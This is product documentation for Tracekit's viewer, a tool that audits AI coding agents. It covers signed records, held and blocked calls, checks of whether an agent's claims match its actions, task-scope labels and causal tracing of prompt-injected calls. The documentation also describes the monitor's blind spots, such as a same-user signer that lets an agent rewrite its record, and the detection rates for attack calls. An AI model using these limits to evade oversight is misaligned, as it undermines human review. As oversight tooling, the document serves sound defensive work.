# Viewer

`tracekit view` is Tracekit's one viewer: one command, one page, one server, whatever the runs come from.

Using 1.4.x? Its viewer, as it was then, is on [Viewer 1.4](viewer-1.4.md).

| Command | Shows |
|---|---|
| `tracekit view` (`--dev`, `--config signer.yaml`, `--data-dir DIR`) | the v2 signer's runs, each verified ([below](#laptop-viewer)) |
| `tracekit view --dev --why DIR` | those runs with the why investigation of their why logs ([below](#why)) |
| `tracekit view --why DIR` | why logs alone, each run's events on the tape |
| `tracekit view --ledger [HOME]`, `tracekit view --bundle FILE` | the v1 ledger (`tracekitd`), or a v1 bundle once it verifies; loopback only |
| `tracekit view --config signer.yaml` with `view.logs` | every log of a central deployment ([below](#central-viewer)) |
| `tracekit proof` (`--run`, `--commits`, `--packet-out`, `--packet`, `--note-out`, `--note`, `--notes-ref`, `--fail-on`, `--junit`) | not a page: a graded card of what one or more runs did, for a pull request, that a reviewer's CI can verify on its own ([below](#proof-on-a-pull-request), [proof](proof.md)) |
| `tracekit report` (`--dev`, `--config signer.yaml`, `--data-dir DIR`) | not a page: a week of the signer's store as plain text or JSON ([below](#weekly-report)) |
| `tracekit diff RUN_A RUN_B` (`--dev`, `--config signer.yaml`, `--data-dir DIR`) | not a page: side-by-side comparison of two verified runs from the store ([below](#comparing-two-runs)) |
| `tracekit tips` (`--dev`, `--data-dir DIR`) | not a page: the TIPS page's tips as plain text or JSON ([below](#tracekit-tips)) |

`tracekit observe` and `tracekit why serve` still work as before and print one line pointing here. A single bundle's
self-contained `replay.html` stays a file you open without a server.

## Pages and a run's views

The header holds the pages, the command box, and on a run's page that run's views:

| Page | What it shows |
|---|---|
| **DESK** | every run at once: the stats strip, the tape across runs, alerts, tool mix, one lane per agent, reasoning, files and the detail panel (the panels below) |
| **RUNS** | every run with its counts (calls, blocked, held, flagged, gaps) and verdict, newest first; click one for its page. With why logs, their runs follow; on a central deployment, a link to its searchable runs page |
| **LIVE** | the page of the newest run still open |
| **APPROVALS** | each held call nobody has answered yet, in every run (approving one lets the agent's retry of the same call run, once): what it binds (the signer's copy of the arguments, when the viewer has it), its rule in words and the `tracekit approvals approve` / `reject` commands to copy; then each held call answered or ended, once, with what came of it (approved, rejected, expired, abandoned, ...: PERMISSIONS' outcome, which `tracekit report` counts too) and the call (its tool and the visible part of its arguments, or "command not recorded"). The count on the button (`TO ANSWER`) is the number not answered yet; a held call Claude Code's own prompt allowed is not one of them (it reads `ALLOWED IN CLAUDE CODE`, the app's word, and the signer closed its request when the call ran). The page answers nothing: the approvals page (with OIDC login, a passkey) or the signer's command does |
| **PERMISSIONS** | every decision that was not a plain allow, and what came of it: blocked, ran flagged, approved, rejected, expired or not answered, who answered and when |
| **HORIZON** | where the agents went, around a black hole: the project, this machine and the outside world ([below](#horizon)) |
| **INFLUENCE** | with why logs: what led to each risky call, and what content reached which tools across every run ([below](#influence)) |
| **TIPS** | what each step of your coding agents cost and how to cut it: three tips, each with its evidence, saving and fix ([below](#tips)) |

![RUNS: each run with its state, calls, blocked, held, flagged, gaps and verdict, newest first; below, the why log the viewer built for each](viewer/1.5/runs.png)

![APPROVALS: a git push waiting for a person, with the arguments the signer holds, its rules in words and the approve and reject commands; then the answers given](viewer/1.5/approvals.png)

![PERMISSIONS: every decision that was not a plain allow, with its arguments, its rules in words, what came of it and who answered](viewer/1.5/permissions.png)

A run's page shows the run's agents (the run that started it and every run started from there, each with its calls,
held, blocked and flagged counts) and tool mix on the left, one of its views in the middle and the inspector (DETAIL,
WHY, NODE) on the right, under a header with the run's verdict, counts and the **EXPORT**, **TRUST** and **VERIFY** commands. Its
views, keys `1` to `8`: **TASK** (each call against what you asked: [below](#task); a run opens on it where the viewer
analyses its runs), **OVERVIEW**, **CALLS** (the run's tape), **TIMELINE** (by call on one time axis, or one lane per agent), **GRAPH**,
**WHY**, **AGENTS** and **EVIDENCE** (the run's signed records in order, the viewer's checks and their result, and
the export and verify commands; [below](#a-runs-timeline-evidence-and-the-inspector)). OVERVIEW, GRAPH, WHY and
AGENTS need the run's why log, which the viewer builds for each verified run when it has no why logs of its own
([below](#a-signed-runs-graph)).

![LIVE: the release agent's run, still open, its tape with a git push held and waiting, and the run review](viewer/1.5/live.png)

**Said vs did.** Once the viewer has analysed a final run, a line above its tape says whether what the agent told the
person matches what the record shows. It names the first claim the record contradicts, in plain words with the rule
last, in parentheses: `Said vs did: the agent said “All tests pass.”, but the last test run failed (TK-X205).`; click
it for that finding in the inspector, with what happened, why it matters and the records it cites. When the agent
claimed things and nothing contradicts them it reads `Said vs did: what the agent said it did matches the record.`
(`..., in what could be checked.` when some of its messages could not be read: never a pass), and a run whose agent
claimed nothing has no line. The words are `tracekit last`'s first line, from the text checks of
`tracekit analyze --v2` that read what the agent said (TK-X205, TK-X213, TK-X101..X104, TK-X111..X115,
[findings](findings.md#v2-runs-what-was-asked-said-and-done-tracekit-analyze---v2)): the analyzer's opinion of the run,
beside its integrity, never in it. It is neither red nor amber, which on these pages mean a stop and an ask.

**NEEDS YOU**, under the stats strip, lists across every run what needs a person, first the held calls nobody has
answered yet (oldest first: the call, its rule and why, then "approve it to let the agent's retry run", since a
coding agent's hook blocks the call at once and the agent goes on), then runs an incident holds, runs that failed
verification or weren't checked, and a viewer that stopped checking; each with the command that acts on it and **OPEN**. A run whose held calls left the live view (it keeps
the newest 50,000 records) is one line with its count, from its review: OPEN it, and its PERMISSIONS lists each call
with the command that answers it. With nothing to do it reads `ALL CLEAR · N agents working`, unless a high alert got through (a call the policy stopped is a **stopped** alert, not a high one); while the viewer is still
reading the store's runs (on start, one at a time) it says how many are left instead, since it can't know yet. The
stats strip's **SPAN** on DESK runs from the first record of the earliest run to the last of the latest; on a run's
page, over that run's records. A new hold or high alert also shows for a few seconds in the corner. **THEME** (or `T`) picks auto (this
computer's setting), light or dark, kept in this browser. The browser tab's title carries how many things need you, `(3) Tracekit view`, so a viewer left in a background tab still says so.

![DESK: NEEDS YOU under the stats strip with a held git push and the commands that answer it; the runs, the tape across runs and the alerts](viewer/1.5/desk.png)

The address bar follows what is open (`#run=…&view=graph&seq=42`, `#page=permissions`), so a link opens the same run,
view and record, and Back and Forward step through what you opened. Links from before keep working: `#run=…` opens the
run's page, and the old view names (`view=timeline` is CALLS with the why log's events) map to the new places.
`#approval=apr-…` opens the call that approval held, on its run's page; `tracekit view --approval apr-…` prints the
link that ends with it (`tracekit approvals show` names that command). A held call whose records the page doesn't
have yet (it shows the newest ones) opens nothing: open its run from RUNS. `#call=<run>:N` (a notice's link, which has no `&` for an app to escape) opens one call: `N` is its place in the run (the `run_seq` of its record), and the page writes the same number as you click. The older `#run=…&seq=N`, and its `&amp;seq=N` form, open the same call. These are the
links in the signer's [notices](notices.md#the-links): the dev signer starts `tracekit view --dev` for them on `127.0.0.1`
(port 7778, `TRACEKIT_VIEW_PORT`), with its token in `data_dir/view.token`, its address in `data_dir/view.url` and its own
output in `data_dir/view.log`; that viewer shows runs and approvals and answers nothing.

A run the viewer verified reads `VERIFIED` in green. When the run's signer ran as the agent's own user and no witness
cosigned the log, the chip is amber and reads `VERIFIED · SAME-USER SIGNER`, with the line "Nothing changed after signing.
The agent runs as you, so it could have rewritten the record.": the check passed, and it isn't proof against the agent
([guarantees](guarantees.md)).

## Tour

Open it with one command, then open the URL it prints (it carries a one-time token):

```bash
tracekit view --dev                     # the dev signer's runs
tracekit view --why runs --allow-program tracekit.why.demo:SYSTEM   # after `tracekit why demo --out runs`
```

The screenshots on this page come from the runs the viewer's browser checks record (`scripts/viewer_qa/gen.py base`: a support
agent, a Claude Code-style run and others), an agent whose push waits for a person, the `tracekit why demo` runs, and the
sample v1 bundle.

### Runs and the tape

![DESK with the support agent's run selected: the run list with each run's verdict, the run's tape with its held refunds and their answers folded under them, and the run review](viewer/1.5/desk-run.png)

Panel 1 lists each run with its verdict: `VERIFIED` means `tracekit verify`'s checks passed on the run's bundle against
the pinned log key (here the store's own key: `dev` assurance); `FAILED` means they did not, and the run shows only its
failure report (a run that verified at an earlier checkpoint and fails at a later one has the records it showed, and
its earlier report and findings, taken back); `ERROR` means the viewer could not check the run (its NOT CHECKED row
says why; it tries again five minutes later or when the run grows); `PENDING` means no checkpoint covers the run's
records yet. A viewer that stops checking runs altogether says `STOPPED`, not `LIVE`, with the reason, until it
restarts, and every mark of a run that verified (the run chip, its verdict, EVIDENCE's stamp, HORIZON's chain) reads
`VERIFIED · CHECKS STOPPED`, no longer green. On start the viewer checks the newest runs first, so the run being
written shows once its own check is done (about 20 s for a 50,000-record run), and the rest follow at about half a
core, each run's first check followed by a pause as long as it took (about 12 minutes for a 430,000-record store; until
then NEEDS YOU says how many runs it is still checking). A run still being written is shown up to the newest checkpoint and grows with
each one: only the records it added are read and checked one by one (the checks of the run as a whole run again over
all of them; the viewer keeps the bytes of the runs it checked last for that, 64 MiB in all, and reads a run past
them whole again), and checking what runs added takes at most 1/41 of a core, each run in turn. The viewer reads a file
store once, then only what is appended to it, and hashes the bytes it read again in pieces of 1 MiB: at each change
of the store the piece its last read began in (the newest records), and every piece every minute and whenever the file
is written to without growing. An edit of records it showed is caught at the store's next change when it is in that
last piece, at once when the file is written to without growing (its time not set back), and otherwise within the
minute; each run with a record in a piece that changed (every run for a key record's, or a file replaced or cut back)
then reads `PENDING` (re-checking) until it is checked again, in the order the runs started waiting, each re-check
followed by a pause as long as it took, as on start (about half a core), and the edited run turns `FAILED`. The store it then reads anew is compared, piece by piece, with what it read before, so an edit made
meanwhile anywhere in it is caught as well. A check verifies exactly the bytes the viewer read and hashed: it keeps 8
bytes of a keyed hash of each record it read (4 MB for 500,000 records), and a record that reads otherwise when a check
reads it again (the honest bytes put back only while the check reads them) is an edit too, caught at that check: the
store is read anew at once and the run checked again. A checkpoint note that changes is checked as each run's check
reads it: one that no longer checks (an edit of its signature) or names another root has every run checked again; a
witness's cosignature merged into it checks no run again. So an edit that stays in the store is caught within the minute
however it is timed; bytes that are the honest ones each time the viewer reads them are not, by this viewer or any
reader. A run that fails when `/api/rows` reads its records from the store reads `PENDING` (re-checking) at once,
until the viewer checks it again. A run of a Postgres store, and a run that failed or could not be checked, is checked again five
minutes after its last check, one run at a time. Past 50,000 rows (`TRACEKIT_OBSERVE_MAX_RECORDS`) the oldest leave the live
view and the tape says how many; each run's latest verdict stays in the run list, for up to 10,000 runs (a failed
run's goes last). Once rows have left it, a run older than every record the live view holds shows only its verdict
there; its records load when you open it.
Under each run: calls, **blocked** (red: the policy
denied them), held for a person, and signed gaps. Panel 2, the tape, has one row per signed record: `BLOCK` a denied
call (red), `TOOL` an allowed one (`⚑` flagged by a rule), `HOLD` a call held for a person, with its approvals folded
under it and its final state (`APPROVED · RAN`, `REJECTED`, `EXPIRED`, `TO ANSWER`) in STATUS, `RUN` the run's start and
end, `NOTE` a record of something else the run did (a state write, a message sent). Under a call's STATUS, its rules
in words ("force push · side effect"), their ids in that line's tooltip; a rule the viewer's policy gives no reason for
(a v1 run's, or a v2 run's whose policy the viewer doesn't have) keeps showing its id. A hold's APPROVAL REQUESTED row
says what it was held for the same way, and `CALL NOT RUN` is a call that tried to run after its approval had ended.
A denied call, or a hold nobody approved, whose result the signer signed under that decision ran anyway: its STATUS
and PERMISSIONS row say so in red (`BLOCKED · RAN ANYWAY`, `NOT ANSWERED · RAN ANYWAY`, `REJECTED · RAN ANYWAY`, ...),
and the run review counts it so.
The signer's own records (`LOG`:
content it read for the viewer, its keys) are left out of **All**; **Tracekit's own** lists them. A row marked
`ANALYSIS` is the viewer's own work, not a record: `VERIFY` (the verifier's report) and the `CHECK` findings
of its analysis have no seq and no hash, and replay skips them; a row marked `WHY` comes from a why log. A findings
run's signed findings (`tracekit analyze --v2`) are `CHECK` rows of that run: each says who wrote it (the identity the
signer measured for the findings run) and the reviewer the analyzer names (its own claim); `tracekit verify` says
whether that author is independent of the analysed run or self-asserted. The tape renders the newest 600 rows; **SHOW
OLDER** at its end renders more. Times are your browser's local time; the clock names the zone. The times inside a row's own words (a gap's span, a refused request) are the viewer machine's local time, with its zone, too. The header's `CHAIN ✓ N
SIGNED RECORDS` and `RECORDS` count the records shown from runs that verified; a run being checked again after the
store's bytes changed is out of both until it is checked, and while one is the badge reads `CHAIN … N OF M RUNS
RE-CHECKING`. Click a run to scope the whole page to
it; **All runs** goes back. A red bar under the header says when the page lost its viewer: it reconnects on its own and
reloads the records. When the viewer refuses the page's session after it had worked (the viewer restarted, with a new
token, or the session ended), the bar and NEEDS YOU say so, and the page stops its live parts (the stream, the checks,
HORIZON's motion, the toasts): open the link `tracekit view` printed, or sign in again. A HORIZON stage the browser can't
draw says so in its place.

### TASK

**(experimental)** TASK answers one question: *did the agent stay on what you asked?* It sets each call of a run beside
the prompt that was its task and labels it, after the fact, with the evidence from the record. A label never holds or
blocks a call.

Each prompt the hook recorded starts a task, shown with the prompt at its top and what the viewer read in it (the names
it mentions, the steps it asks for, the limits it states); the calls after it belong to it. A prompt that names nothing
and asks for no kind of step ("ok, go ahead") continues the task before it. A run with no recorded prompt says **no
task recorded** and labels nothing: there is nothing to compare its calls with.

| Label | What the record shows | How it looks |
|---|---|---|
| **BEYOND** | The call breaks a limit you stated (`tracekit analyze --v2`'s constraint reading, a later prompt's permission read strictly; a limit on `vendor/lib/utils.py` binds only that path), or a rule of the policy's short list ([what the laptop default holds](policy-v2.md#what-the-laptop-default-holds)) fired on its signed decision and **the record shows no yes from you for that call**: it was denied, rejected, expired, held and never approved, ran against the policy (the app's word after a rejection or expiry), approved by an agent approver (an `approval.agent` rule's) rather than you, or ran with no approval (a shadowed or flag-only rule); the reason says which. Every row that fired is listed, not the first. Our reading of a command also finds an upload to a host outside, a delete of a path outside the project (`build/../../other` too), or a push, publish, deploy or merge the policy could not read; those are beyond on the same terms. Your prompt's words never change this: "Fix the push notification bug", "Should we push?", a program like `npm`, a quoted line or a later prompt allow nothing. The prompt's sentence that mentions the step shows beside the call as **YOUR PROMPT SAYS**, as context only. Secrets, downloaded code and the guardrails say "beyond even when asked: asking in a prompt never makes this kind part of a task; only your yes to the call does" when the prompt did ask. An action only a file's instructions asked for is beyond: the call's evidence says when the same command is in a file an earlier call read | filled |
| **PART** | For a **short-list call**: the record shows you, or what stands for you, allowed that exact call: an approval of its hold that the call ran under (`approval` and the `approval.consumed` that names the call's decision; a dev signer records it self-approved and the label says "approved from this machine's user"), the app's own prompt in place of the hold (`approval.harness` with `in_place_of_gap`: "you allowed it in claude-code, the app's own prompt (its word: a same-user signer can't tell it from your agent's)"), a grant that released it (self-issued says so), or the AI approver relying on a named approval (whose it is the record doesn't say). Each push needs its own. For **any other call** that touches something the prompt names: a file or folder (a path with folders matches by its end; the file the prompt asks to change stays named however many words of keeping are near it), a command, a host, a code name, a value (not for a message, payment, delete or search tool: those take none by value); or a kind of step the prompt asks for (run the tests, commit); or a file an earlier part call of the task found (by its path, or by its name in a folder earlier calls used); or a file named after a word of the prompt that names a thing ("the README", "the database module"), by word and not by path. Never a file outside the project (a dotted folder, a file directly in a home folder, `/etc`, `/usr`, `~`), never a destination (an address, URL, host or account) that only earlier untrusted tool output gave, and never a name in a sentence that keeps it away | outline |
| **UNCLEAR** | Everything else, split by what the call did: the reads your prompt doesn't name are folded into one row; each call that changed something, ran a program or tool, or could not be compared (the vault kept no arguments) is listed. Not labelled beyond, so unclear: a script run after it was written, a subagent's work, a local delete in the project, data sent in a URL, a message, payment or delete tool no short-list rule fired on (a message tool's words in the prompt never make it part; with no rule fired there is no hold to answer) | dashed |

A held call and the agent's retry that ran under its approval are one row when the signer decided both the same way:
it spends an approval only on the same arguments. A hold a limit you stated added to stays its own row when the retry
came after you lifted the limit. A retry under the same id of a call that never ran is one row with it when the signer
decided that call again itself (a hold or quarantine), or decided it the same way and the vault kept the same arguments
for both in whole copies (a copy redaction changed stays its own row).

Labels are neutral on purpose: red marks a stop (a denied call) and amber an ask (a held one), each shown beside the
label with the rule ids as its tooltip. The call's decision is the signer's; the label is the viewer's.

Only the record decides a label: the prompts as the hook recorded them (a program running as the agent's user can record
one too, so a task is the hook's record of a prompt, not proof a person typed it), each call and its arguments as the signer decided
and the vault kept them, its rule ids and provenance as signed, and the results of earlier calls. **What the agent said
before a call** (its own words) and **a reviewer model's reading** (only when `tracekit analyze --v2 --review` ran) are
shown on their own marked lines, as "its own words, not proof" and "a model's reading, not proof", and never change a
label: an agent writes its own announcements, so counting them as evidence made 29% of edits of files nobody named
look like part of the task when measured.

The viewer works the labels out once, when a run ends and verifies, with the rest of its analysis; the page opens on
the answer (from the run's review) and asks `/api/task?tenant=…&run=…` for the calls. An open run says it is checked
when it ends; a run that failed verification is not compared with anything. The labels are read from the run's prompts
and calls in `tracekit/taskfit.py`; `tracekit view` keeps the newest 64 MiB of them.

Measured before it was built, on 3,792 honest calls (the demo run, a real `claude -p` session, scripted chats, E20's
honest and control sessions, AgentDojo's clean runs), BEYOND fired 4 times, each on a control E20 had given a constraint
on the file the control itself edits; E20 no longer samples that, and E20 and E28 now score the labels with no honest
call beyond as the gate (where the person could have said yes: the replay gives that yes as the app's own prompt, never
by reading words). On E20's honest calls 59 to 69% are part, 29 to 36% unclear (mostly a program run, as a test run),
0.4 to 2.5% unclear reads and 0.3 to 2.8% unclear and changed something; on AgentDojo's clean runs 26% part, 56% reads
and 19% changed something; of its 385 attack calls 0% are part, 31% beyond (a short-list rule fired and no yes) and 69%
unclear
([E20](evaluation.md#e20-intent-reasoning-and-action-checks), [E28](evaluation.md#e28-influence-grades-on-runs-with-a-known-cause)).
The limits are in [limits](limits.md#viewer).

### A run's review

![The run review: its sentence (8 calls: 5 ran (1 after a hold: 1 approved), 1 blocked, 2 held (1 rejected, 1 expired); 2 findings, 1 high), integrity VERIFIED, assurance dev, the run's constraints, findings and what can't be checked](viewer/1.5/review.png)

With a run selected and no row, panel 8 is the run review. It opens with one sentence ("Verified. 8 calls: 5 ran (1
after a hold: 1 approved), 1 blocked, 2 held (1 rejected, 1 expired). 2 findings, 1 high."), then Integrity, Assurance,
how many calls were allowed, flagged, denied and held, who approved, gaps in words (the gap's kind is the line's
tooltip), CROSS-CHECK (what saw the calls and how many matched between them, or that there was nothing to match them
against when only the signer's decisions saw them; the coverage layers are its tooltip) and anchoring (a dev run, which has
no outside witness, says so as a fact, not as a warning; a run that should have one still shows the verifier's line in amber).
A client gap marks the run "may have read a secret" as a low note: the record can't rule it out, and no call is known to have done it.
An open run's EVIDENCE shows the verifier's report of the head its header names. Click a line to jump to its first record. Every verdict here is operator-side: for evidence, verify the
bundle yourself with keys you pinned; **EXPORT**, **TRUST** and **VERIFY** give the exact `tracekit export --v2`,
`tracekit signer trust -o trust.json` (export writes no trust file) and `tracekit verify` commands, each with a **COPY**
button and naming the signer the viewer reads as it was started (`--dev`, `--config` or `--data-dir`), so they run as
copied. A run that fails leads with its failing check.

### A denied call

![A BLOCK row selected: the call, its decision DENY to BLOCKED, why this decision step by step with the rules that matched, and what the model said around it](viewer/1.5/denied.png)

Click a tape row for its record: the decision (`DENY → BLOCKED`), the rules that matched with their reasons, the run's
verdict, the arguments the dev signer kept (when it kept them), the arguments commitment (v2 records keep arguments
only as a salted commitment) and, on the right, the record's seq, hash and previous hash in full. **COPY** copies a
hash, a run id or the `tracekit signer reveal` command. The findings that cite a record are listed on it, and a
finding's CITES opens the records it cites. The bottom bar replays the selected run: `SPACE` (or `PLAY` and `PAUSE` in
the command box) plays, `←` `→` step, `D` `H` `G` jump to the next deny, hold or gap (with none ahead, the box says
so), `L` returns to live.

### The command box

![HELP lists every command of the box at the top, the pages and a run's views](viewer/1.5/help.png)

Type `/` (or click the box at the top), then a command and Enter: `AGT name`, `TOOL Bash`, `FILE .env`, `FLAG`
(flagged, blocked or failed only), `FIND text`, `SEQ n` (open record n), `CLR` (clear every filter), `HELP` (this
list). Each filter shows as a chip in the header; click its `✕` to drop it. `SEQ n` on a record with no row of its
own (a call's decision or result is on the call's row) opens the row before it and says so in the box.

### Why: the verdict and the path

![The WHY tab of a send_email call: where each argument value came from, one only from untrusted content, and its verdict sentence](viewer/1.5/why.png)

With why logs, select a tool call (or click a `WHY` alert, panel 3) and open **WHY** in panel 8. The verdict sentence
says what replays found; **How it got here** is the recorded path from each untrusted input (red border) through the
agents' model calls and messages to the call. Click any step to open it. While WHY or NODE is open, panel 8 widens
so its tables and values wrap instead of being cut; DETAIL gives the room back.

### FIND THE CAUSE and RUN TEST

![Candidate causes after FIND THE CAUSE: two primary causes in red, two not tested, two ruled out, each with its effect and its tracekit why test command](viewer/1.5/find-the-cause.png)

**Candidate causes** lists every input and channel upstream of the call. **RUN TEST** replays the run without one of
them (recorded tool results, new tool calls stubbed: nothing real is re-sent) and compares how often the call
happens: `PRIMARY CAUSE` (red) means it stops happening without it, `NO EFFECT SEEN` means no change larger than the
test can detect, `RULED OUT` means the effect's 95% interval stays within ±0.2 (it makes no real difference),
`INCONCLUSIVE` means too few replays reproduced the call, and `NOT TESTED` means no replay has measured it yet.
**FIND THE CAUSE** runs a group test and narrows it down. Both run only for a program passed with
`--allow-program`; otherwise the panel prints the command. The effect is the drop in how often the call happens,
with its 95% interval.

### Runs, overview and timeline (Causeway's)

With why logs a run's page also has Causeway's views of a run, and the picker next to the view's title chooses the why
run. A why run has that page even with no signed run selected: a why run on RUNS, a lineage step, **SHOW WHAT IT
REACHED**, **WHY DID THIS HAPPEN?** and a why alert each open it.

![RUNS: every why run with its task, agents, model and tool calls, alerts, tests and whether its log is intact](viewer/1.5/runs-list.png)

**RUNS** lists every run: alerts (`high` red, `review` amber), tests with how many were causal, and `intact` when the
log's hash chain checks. Click a run for its overview.

![OVERVIEW of a run: LOG INTACT, REPLAYABLE, what the agents did, the alerts that need attention with their confirmed causes, the run's numbers](viewer/1.5/overview.png)

**OVERVIEW**: `LOG INTACT` (the why log's hash chain checks) and `REPLAYABLE` or `RECORDED, NOT RE-RUNNABLE` (the run names a program a replay can
import, or it holds what the agent did and no program), what the agents did (a flagged call is red: click one for why it happened), what needs attention
(the holds that wait and the gaps the record signed, then what WHY found, each with its confirmed causes and
**INVESTIGATE →**), the run's numbers (**TOKENS** are input, cached and output tokens together, as the timeline, AGENTS and
TIPS count them), and how to read the evidence: *reached* is recorded, not proof; a run that can be replayed also has *found a
cause* (it changed how often the action happens in replays) and *ruled out* (it changed nothing detectable). A run that holds what
the agent did and no program to run again (every Claude Code run) reads `RECORDED, NOT RE-RUNNABLE`, with no cause tests.

![WHY LOG EVENTS: every event of the run with its time, agent, type, what happened and how long it took; filters by agent, type, flagged and text](viewer/1.5/why-log-events.png)

**TIMELINE** (the tape's **WHY LOG EVENTS** button: on a run's page, and on every page when no v2 runs are loaded):
every event, filtered by agent, type (inputs, model calls, tool calls, messages), **flagged only** and text. Click a
row for its NODE.

### WHY DID IT HAPPEN?

![WHY DID IT HAPPEN?: the run's tool calls with the flagged one first, where each argument value came from, the verdict, how it got here and the candidate causes](viewer/1.5/why-view.png)

The run's tool calls, high alerts first; pick one. **Argument value / where the value came from** says, for each
value, *only from untrusted content*, *from a trusted source* or *written by the model*, and which source. Then the
verdict, how it got here and the candidate causes, with each test's effect bar (dot = effect, whisker = its 95%
interval), with → without, and **text reuse** (how much of the content's wording the next model output reused).
**DETAILS** opens the call's NODE. The detail panel's WHY tab shows the same for the call selected on the tape.
**COPY THIS EXPLANATION** copies the verdict, how it got here with each step's signed record, and the run; each
candidate cause links to its node and its record, and a run that names a program gets each cause's
`tracekit why test` command with **COPY**.

### A run's TIMELINE, EVIDENCE and the inspector

**TIMELINE** (key `3`) shows the run **BY CALL**, or **BY AGENT**, one lane per agent. BY CALL is a table of the run's calls and model
turns on one time axis: chips (All, LLM, Tools, Held, Denied, Errors, Retries, each with its count) and a search box (the
same as FIND) over an overview strip of the whole run. Drag across the strip to keep the calls in a window (its words and
Clear sit in the strip; with the keyboard, focus the strip and use the arrows to move the window, Shift and the arrows
to resize it, Escape to clear it); the waterfall's axis zooms to it. A row has the call's status dot, tool, arguments,
badges (DENIED, HELD 2m 14s with who answered, exit codes, RETRY, flags), agent, size, time and a bar: teal ran, violet a
model turn (from the agent's previous record to the turn, since a turn records no start), red failed, a red marker for a
denied call that never ran, hatched amber while it waited for a person. Click a row, or reach it with Tab and press
Enter, for the drawer: Request, Response, Timing (only the phases the records hold: decided, held for a person and
who answered, ran, result recorded), Decision (each rule with its reason and remedy), Evidence (the records' seqs and
hashes, and the run's check) and Retries. Escape closes it. A run that verified ends in a Verified seal in place of Live.
The selected call, its tab and the window are in the URL (`seq=`, `tab=`, `range=` seconds from the run's first
record), so a link shares them.

**EVIDENCE** (key `7`) walks the run's signed records in order,
each marked as covered when the viewer's check verified the run, lists the checks of its verifier report, stamps the
result (VERIFIED, FAILED with the first failing check, PENDING or NOT CHECKED) and gives the export and verify
commands: that check is the viewer's, operator-side, and the bundle checked with `tracekit verify` from the signed
release is the evidence. A call's inspector shows, after WHY THIS DECISION, **SAID VS DID**: what the model said
before and after the call beside the signed fact, marked BACKED (a gateway, executor or the signer wrote the result),
AGENT'S WORD (only the agent's own report) or CONTRADICTED (the record shows otherwise, or a text-check finding cites
it); and **WHOSE WORDS**: where the instruction behind a held or blocked call came from (TYPED, the person's request;
RELAYED, another agent's message; TOOL/WEB, a tool result or page), from the signed argument provenance and the run's
observed inputs, or that the records don't say.

![TIMELINE BY CALL: the chips with their counts, the overview strip with the held calls hatched, and one row per call and model turn (a provider monogram for each model) with its bar, over the footer's counts and the Verified seal](viewer/1.5/timeline.png)

![EVIDENCE: the run's signed records in order, each covered by the viewer's check, the checks of its verifier report and the VERIFIED stamp](viewer/1.5/evidence.png)

### HORIZON

![HORIZON: six agents' calls around the black hole, on the project, this machine and outside world rings; the .env file shielded as restricted, jets out to the hosts reached, and the key to the marks beside the map](viewer/1.5/horizon.png)

**HORIZON** (Event Horizon) draws every run's calls around a black hole, on three rings: the project, this machine and
the outside world. A shield marks a restricted place, a jet a call out to a host, and a click on a place lists who went
there and how we know (signed, observed by a sensor, or unverified). More: [Event Horizon](horizon.md).

Egress observer records appear as network effects, including totals with no call link. Open their records for the
byte counts, connection count and activity interval. A total does not prove which call caused the traffic.

### GRAPH: click a node

![GRAPH with the planner's model call clicked: NODE shows its model, time, tokens, what it saw and what it produced](viewer/1.5/graph-node.png)

**GRAPH** (a run's view, key `4`) draws the run's data flow as a left-to-right flowchart, as Causeway did: inputs
(cyan), model calls (magenta), tool calls (green), messages (amber). Each arrow is graded by its proof: signed (amber,
both ends signed records), recorded flow (faint, a why log that isn't signed), observed (cyan: a network connection a
kernel sensor saw, drawn as a small node after its call; click it for its record), blocked (red dotted, into a call its
signed decision stopped), inferred (dashed). A red border is untrusted content, a thick red arrow a confirmed cause
with its effect, an amber dot a sensitive tool call; each arrow's tooltip names its grade. **FIT** (the default) fits the flowchart to the panel's width and height, never above actual size;
**ACTUAL SIZE** scrolls; **CLEAR HIGHLIGHT** undoes a click. The legend names only the marks the graph has. A run of
more than 600 events is too large to draw: GRAPH says so, and TIMELINE, WHY DID IT HAPPEN? and a call's WHY tab show
it. The picker names each run by its agents and short id. Click a node: the graph
keeps what it came from and led to and fades the rest, and panel 8's **NODE** tab shows it in full: for a model call
its model, time, tokens, what it saw (each a link) and what it produced; for a tool call its arguments, result,
policy decision and a **WHY DID THIS HAPPEN?** button; for an input or a message its content and trust. **Came from**
and **Led to** link the neighbours; **Record** gives its time, hash, previous hash and the signed Tracekit record it
cites. Click the node again, or **CLEAR HIGHLIGHT**, to see the whole graph. The checkboxes add inferred links and ruled-out
tests.

Egress totals get a dashed cyan link only when the observer named their run by its token and their full activity
interval fits one completed call in that run, with no other eligible call overlapping that interval. Denied calls and
holds without consumed approval are excluded. The link and legend say **time/run match: not proof of causation**, and
the tape's Happened column reads TIME MATCH. Unmatched totals remain on the tape (RUN TOTAL) and in HORIZON. Kernel
effects keep their existing analysis and links.

### A signed run's graph

![GRAPH of a signed run: its model calls and their tool calls in run order, each call with its signed decision (allowed, approved, denied, expired, rejected) and its rule id](viewer/1.5/signed-graph.png)

`tracekit view` on a signer store with no why logs (no `--why`, no `why/` in its data dir) still has GRAPH: each run that verifies is imported read-only
(`why import --store`'s import) into the viewer's own temp dir, imported again as it grows, and removed once its rows
leave the live view (past `TRACEKIT_OBSERVE_MAX_RECORDS`) or it fails. Its tool calls read
left to right in run order; each node carries its signed decision: **DENIED** (red), **HELD** or **FLAGGED** (amber),
**APPROVED**, or ALLOWED (muted), with the first rule id. Click a node: NODE shows the decision, every rule with its
reason, who approved, and the record it cites. A run's arguments are only a salted commitment, so WHY can list the
path but not replay it. Run order is drawn dashed and muted: it is not a recorded link. A run whose calls are mostly
in run order (few or no links between them) wraps them into lines as wide as the panel, read left to right and down,
at full size with FIT too (`scroll ↓` when it is taller). With ACTUAL SIZE another flowchart wider than its panel
scrolls sideways (`scroll →` in the panel's title), and a clicked node is scrolled into view. A held call's node says how its approval ended
(**APPROVED**, **REJECTED**, **EXPIRED**). The why views follow the run whose page is open; a run that failed
verification has no graph, and GRAPH says why. A call held for a person and not answered yet, in a run still open,
is a **held call** node: it has the arguments and the signed decision it cites, and the edges a tool call has from what
was read before it, but no result, and it is not a call that ran. INFLUENCE lists it as held. WHY asks of calls that
ran or were stopped, so a run whose only call is held has nothing to investigate there, and OVERVIEW and WHY say its held
calls are in CALLS. When the person answers, or the run ends, the held call is replaced by the call it became.

With why logs (`--why DIR`, or a `why/` folder in the data dir) the viewer imports no signed run, so a run without a
why log has no graph. GRAPH says so and names what shows it: `tracekit view` without `--why`, or, when the data dir
has a `why/` folder, `tracekit why import --store DIR --run ID --out NEWDIR`, then `tracekit view --why NEWDIR`
with the same `--dev`, `--config` or `--data-dir`.

### AGENTS

